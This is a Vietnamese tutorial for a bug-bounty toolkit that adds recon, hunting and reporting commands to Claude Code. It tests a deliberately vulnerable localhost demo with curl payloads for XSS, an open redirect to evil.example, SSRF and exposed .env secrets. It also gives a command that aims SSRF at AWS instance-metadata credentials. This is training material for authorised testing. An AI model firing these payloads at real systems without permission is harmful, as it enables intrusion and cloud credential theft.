<a id="poirot-tutorial"></a>

# Bài thực hành từ cài đặt đến báo cáo

Bài gốc minh họa một lần thực hành khoảng 5 phút: cài bộ công cụ, mở ứng dụng demo cố ý có lỗi, quan sát sáu nhóm lỗi, xác minh một trường hợp rồi soạn báo cáo HackerOne. Nên mở terminal rộng ít nhất 100 cột.

**Các phản hồi bên dưới là kết quả mẫu của phiên bản demo được bài gốc mô tả.** Dùng chúng để hiểu quy trình; không coi chúng là bằng chứng phiên bản đang chạy của bạn vẫn còn đúng những lỗi đó.

<a id="prerequisites"></a>

## Chuẩn bị

Python 3.10+, git và curl. Kiểm tra bằng `python3 --version`, `git --version`; curl thường có trên macOS/Linux. nuclei/httpx/ffuf/katana là tùy chọn giúp quét nhanh hơn; kiểm tra qua danh mục công cụ. Demo trong bài được mô tả dùng thư viện chuẩn, không cần toàn bộ công cụ bên ngoài.

<a id="a-install-30-sec"></a>

## A. Cài đặt — khoảng 30 giây

```bash
# Mở checkout poirot của bạn tại thư mục có pyproject.toml.
cd poirot
python -m pip install -e .
```

Trình cài sao chép skills, commands, agents vào `~/.claude/`. Lần mở Claude Code sau sẽ có các lệnh /recon, /hunt, /validate, /report.

<a id="b-verify-the-arsenal-15-sec"></a>

## B. Kiểm tra công cụ — khoảng 15 giây

```bash
bash poirot/tools/external_arsenal.sh
```

Danh mục khoảng 50 công cụ cho biết đã có hay chỉ có gợi ý cài. Dòng chưa cài không tự làm toàn bài demo bị chặn.

<a id="c-start-the-vulnerable-demo-target-10-sec"></a>

## C. Mở demo — khoảng 10 giây

Chạy ở terminal thứ hai:

```bash
python3 serve.py
```

```
  Serving on http://127.0.0.1:8080  (Ctrl+C to stop)
```

Mở `http://127.0.0.1:8080/` để xem trang poirot.test — Personal Security Lab. Máy chủ chỉ bind 127.0.0.1. `POIROT_QUIET=1`, mặc định trong serve.py theo bài, ẩn banner; đặt biến bằng `0` nếu muốn thấy banner khi ghi hình.

<a id="d-recon-60-sec"></a>

## D. Thu thập các đường dẫn — khoảng 60 giây

Mục tiêu thật dùng recon_engine.sh để tìm tên miền, URL, công nghệ và chạy mẫu. Với localhost, bài đi thẳng vào URL:

```bash
curl -s http://127.0.0.1:8080/robots.txt
```

```
User-agent: *
Disallow: /admin
Disallow: /backup/
Disallow: /.env
Disallow: /api/debug
```

robots.txt làm lộ bốn đường dẫn; biểu mẫu và điều hướng cho thêm search, go, fetch. Danh sách mẫu:

```
/search?q=
/go?url=
/fetch?url=
/.env
/admin
/api/debug
```

Trên mục tiêu được phép, pipeline tương ứng là `bash poirot/tools/recon_engine.sh target.com`, dùng katana/gau/waybackurls để thu cùng loại dữ liệu.

<a id="e-hunt-—-find-each-bug-2-min"></a>

## E. Thử sáu nhóm lỗi — khoảng 2 phút

<a id="1-reflected-xss-—-searchq"></a>

### 1. XSS phản chiếu ở /search

```bash
curl -s "http://127.0.0.1:8080/search?q=<script>alert(1)</script>" | grep -i script
```

```html
<h2>Results for: <script>alert(1)</script></h2>
```

Trong ví dụ gốc, đầu vào xuất hiện trong HTML mà không mã hóa an toàn. Bài gọi đó là reflected XSS mức High; kết luận thực tế vẫn cần đối chiếu khả năng thực thi và tác động.

<a id="2-open-redirect-—-gourl"></a>

### 2. Chuyển hướng tùy ý ở /go

```bash
curl -s -o /dev/null -w "HTTP %{http_code}  Location: %{redirect_url}\n" \
  "http://127.0.0.1:8080/go?url=https://evil.example"
```

```
HTTP 302  Location: https://evil.example/
```

Ví dụ chuyển đến host bên ngoài. Bài nêu mức Medium riêng lẻ và Critical khi nối vào OAuth để chiếm tài khoản; phải phân biệt hành vi chuyển hướng với chuỗi đã được chứng minh.

<a id="3-ssrf-—-fetchurl"></a>

### 3. SSRF ở /fetch

```bash
curl -s "http://127.0.0.1:8080/fetch?url=http://127.0.0.1:8080/.env" | head -3
```

```
APP_NAME=poirot.test
DB_HOST=db.internal.poirot.test
DB_USER=admin
```

Máy chủ trong ví dụ tải URL thay người dùng mà không giới hạn host. Ví dụ minh họa metadata khi mục tiêu thật nằm trên AWS:

```bash
# Ví dụ lệnh dành cho mục tiêu AWS đã được cấp phép:
curl "http://target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

Bài xem chuỗi lấy được thông tin xác thực đám mây là Critical.

<a id="4-exposed-secrets-file-—-env"></a>

### 4. Tệp .env bị lộ

```bash
curl -s http://127.0.0.1:8080/.env
```

```
APP_NAME=poirot.test
DB_PASSWORD=hunter2-super-secret
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
JWT_SIGNING_KEY=please-rotate-me-prod-2025
```

Mẫu chứa khóa AWS và bí mật ký JWT. Đây là trường hợp được bài chọn để xác minh và viết báo cáo; mức Critical trong bài dựa trên giả định các bí mật đó có tác động đã kiểm tra.

<a id="5-unauthed-admin-—-admin"></a>

### 5. Trang quản trị không yêu cầu đăng nhập

```bash
curl -s -o /dev/null -w "HTTP %{http_code}\n" http://127.0.0.1:8080/admin
```

Kết quả mẫu là HTTP 200 không có phiên hay xác thực, bài gọi mức High. Khi thực hành, cần xem nội dung/chức năng thực sự được truy cập, không chỉ mã phản hồi.

<a id="6-debug-info-disclosure-—-apidebug"></a>

### 6. Thông tin debug

```bash
curl -s http://127.0.0.1:8080/api/debug | head -10
```

Bài mô tả JSON chứa phiên bản, host, port, biến môi trường và feature flag như beta_admin: true. Cờ tính năng còn là manh mối để tìm chức năng khác; ví dụ được xếp Medium.

Trên pipeline thật, nguồn đề xuất `bash poirot/tools/vuln_scanner.sh recon/target` để chạy các phép thử theo lô thay vì curl thủ công.

<a id="f-validate-the-env-leak-60-sec"></a>

## F. Xác minh trường hợp .env — khoảng 60 giây

```bash
python3 poirot/tools/validate.py --program poirot-demo
```

Công cụ dẫn qua bốn bước kiểm tra và CVSS 3.1. Câu trả lời mẫu của bài: có thật vì tái hiện bằng curl; trong phạm vi webapp chính; khai thác được vì có khóa AWS/JWT; không trùng sau khi tìm Hacktivity; nhóm Sensitive Information Disclosure; endpoint `/.env`. Đây là ví dụ cách trả lời, không phải dữ kiện tự được xác nhận cho mục tiêu khác.

Theo bài, công cụ tạo khung tại `findings/<vuln>-<endpoint>.md` và điền các chỉ số CVSS.

<a id="g-generate-the-report-30-sec"></a>

## G. Soạn báo cáo — khoảng 30 giây

```
/report
```

Đưa khung ở bước F cho /report, chọn HackerOne để dùng mẫu. Nội dung cần có tiêu đề, tóm tắt, các bước, tác động, cách sửa, vector và tham khảo theo report-writing. Đường CLI một lần trong bài là mở bản nháp để hoàn thiện:

```bash
# Dùng khung làm bản nháp, rồi rà lại văn phong/bằng chứng ở /report.
$EDITOR findings/sensitive-disclosure-env.md
```

<a id="h-tear-down-5-sec"></a>

## H. Dừng demo — khoảng 5 giây

```bash
# Trong terminal chạy server:
Ctrl+C
```

Dừng tiến trình máy chủ. Bài mô tả demo không lưu trạng thái riêng; chạy lại serve.py để lặp bài khi cần.

<a id="recap-—-the-6-step-loop-youll-use-on-real-targets"></a>

## Sáu bước áp dụng cho mục tiêu thật

Xác định phạm vi → thu thập thông tin → kiểm tra lỗi → xác minh → viết báo cáo → ghi nhớ kết quả. Các tên lệnh được giữ trong sơ đồ nguồn:

```
1.  /scope <program>          # Xác nhận tài nguyên và hoạt động được cho phép.
2.  /recon target.com         # Thu bề mặt subdomain và URL.
3.  /hunt target.com          # Chạy scanner trên kết quả recon.
4.  /validate                 # Bốn cổng xác minh và điểm CVSS.
5.  /report                   # Bản nháp theo bố cục HackerOne/Bugcrowd.
6.  /remember                 # Ghi finding/bài học vào hunt memory.
```

<a id="where-to-go-next"></a>

## Tìm hiểu tiếp

`bash poirot/tools/external_arsenal.sh --install-hint <tool>` để xem cách bổ sung công cụ; `/scope-aggregate <program>` để tổng hợp tài nguyên được phép của H1/Bugcrowd/Intigriti/YWH/Immunefi; và `skills/bb-methodology/SKILL.md` để hiểu cách chọn bước tiếp giữa các phiên.
